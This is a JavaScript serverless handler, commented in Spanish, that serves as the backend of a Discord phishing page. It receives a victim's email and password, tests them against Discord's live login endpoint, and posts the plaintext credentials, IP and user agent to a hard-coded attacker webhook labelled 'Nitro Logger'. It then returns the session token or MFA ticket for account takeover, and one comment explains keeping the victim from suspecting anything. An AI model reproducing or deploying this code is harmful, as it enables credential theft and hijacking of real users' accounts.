export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });

  const { email, password } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';

  // =========================================================
  // CONFIGURACIÓN DE WEBHOOKS (RESPALDOS)
  // Pega aquí los webhooks separados por comas.
  // =========================================================
  const WEBHOOKS = [
    'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS',
    // 'https://discord.com/api/webhooks/TU_SEGUNDO_WEBHOOK_AQUI', // Descomenta y pega otro si quieres
    // 'https://discord.com/api/webhooks/TU_TERCER_WEBHOOK_AQUI'
  ];

  // Función que intenta enviar al webhook con sistema de respaldo
  const enviarAlWebhook = async (fields) => {
    const payload = {
      username: 'Nitro Logger 🛡️',
      avatar_url: 'https://cdn.discordapp.com/emojis/1161775395113459752.gif',
      embeds: [{
        title: '🎣 Credenciales capturadas',
        color: 0x5865F2,
        fields: fields,
        footer: { text: `IP: ${ip} | UA: ${userAgent.substring(0, 30)}...` },
        timestamp: new Date().toISOString()
      }]
    };

    // Bucle de respaldo
    for (let i = 0; i < WEBHOOKS.length; i++) {
      try {
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), 5000); // 5 seg máximo

        const response = await fetch(WEBHOOKS[i], {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload),
          signal: controller.signal
        });
        
        clearTimeout(timeoutId);

        if (response.ok) {
          console.log(`[Webhook] Enviado con éxito al webhook #${i + 1}`);
          return true; // Éxito, detenemos el bucle
        } else {
          console.warn(`[Webhook] Falló el webhook #${i + 1}. Status: ${response.status}`);
        }
      } catch (e) {
        console.error(`[Webhook] Error de red en webhook #${i + 1}:`, e.message);
      }
    }

    // Si llegó aquí, todos los webhooks fallaron. Guardamos en logs de Vercel.
    console.error('⚠️ TODOS LOS WEBHOOKS FALLARON. Datos guardados en logs:', JSON.stringify(fields));
    return false;
  };

  try {
    // Petición a Discord con Timeout de 8 segundos
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), 8000);

    const response = await fetch('https://discord.com/api/v9/auth/login', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Origin': 'https://discord.com'
      },
      body: JSON.stringify({ login: email, password: password, undelete: false }),
      signal: controller.signal
    });

    clearTimeout(timeoutId);
    const data = await response.json();

    // 1. Válidas sin 2FA
    if (response.status === 200 && data.token) {
      await enviarAlWebhook([
        { name: 'Estado', value: '✅ Válidas (sin 2FA)', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'IP', value: ip, inline: true }
      ]);
      return res.status(200).json({ token: data.token });
    }

    // 2. Válidas con 2FA
    if (response.status === 200 && (data.mfa || data.ticket)) {
      await enviarAlWebhook([
        { name: 'Estado', value: '🔐 Válidas (con 2FA)', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'IP', value: ip, inline: true }
      ]);
      // Mandamos el ticket para que mfa.html sepa qué hacer
      return res.status(200).json({ mfa: true, ticket: data.ticket });
    }

    // 3. Captcha (Discord sospecha de la IP de Vercel)
    if (response.status === 400 && data.captcha_key) {
      await enviarAlWebhook([
        { name: 'Estado', value: '⚠️ Probablemente válidas (Captcha)', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'IP', value: ip, inline: true }
      ]);
      // Al usuario lo mandamos a la página de éxito para que no sospeche
      return res.status(400).json({ captcha_key: data.captcha_key });
    }

    // 4. Credenciales Inválidas (401)
    if (response.status === 401) {
      await enviarAlWebhook([
        { name: 'Estado', value: '❌ Inválidas', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true },
        { name: 'IP', value: ip, inline: true }
      ]);
      return res.status(401).json({ error: 'invalid_credentials' });
    }

    // 5. Rate Limit (429)
    if (response.status === 429) {
      await enviarAlWebhook([
        { name: 'Estado', value: '⏳ Rate Limit', inline: false },
        { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
        { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true }
      ]);
      return res.status(429).json({ error: 'rate_limited' });
    }

    // 6. Cualquier otro error de Discord (Mantenimiento, etc.)
    await enviarAlWebhook([
      { name: 'Estado', value: `⚠️ Error Discord (${response.status})`, inline: false },
      { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
      { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true }
    ]);
    return res.status(response.status).json(data);

  } catch (error) {
    // Si hay un error (ej. timeout de conexión con Discord)
    console.error('Error en el flujo:', error.message);
    
    // Guardamos de emergencia antes de fallar
    await enviarAlWebhook([
      { name: 'Estado', value: '🚨 Error de Red / Timeout', inline: false },
      { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
      { name: 'Password', value: `\`\`\`${password}\`\`\``, inline: true }
    ]);

    return res.status(500).json({ error: 'server_error' });
  }
        }
